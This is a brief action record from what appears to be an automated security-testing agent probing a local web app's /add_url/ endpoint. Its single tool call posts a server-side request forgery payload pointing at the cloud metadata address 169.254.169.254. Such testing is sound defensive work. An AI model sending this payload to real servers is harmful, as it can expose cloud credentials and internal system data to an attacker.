# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试/add_url/ POST元数据地址载荷

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, timeout 10s","directly_call_identifier":"ssrf_slash_meta","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"method\": \"POST\", \"url\": \"http://127.0.0.1:5003/add_url/\", \"post-params\": \"url=http://169.254.169.254/latest/meta-data/\", \"timeout\": 10, \"show-request\": \"yes\", \"redirect-times\": 3, \"https\": \"auto\"}","human_readable_thought":"测试/add_url/ POST元数据地址载荷","identifier":"ssrf_slash_meta_test","next_movements":[{"id":"ssrf_slash_meta","op":"doing"}]}
```

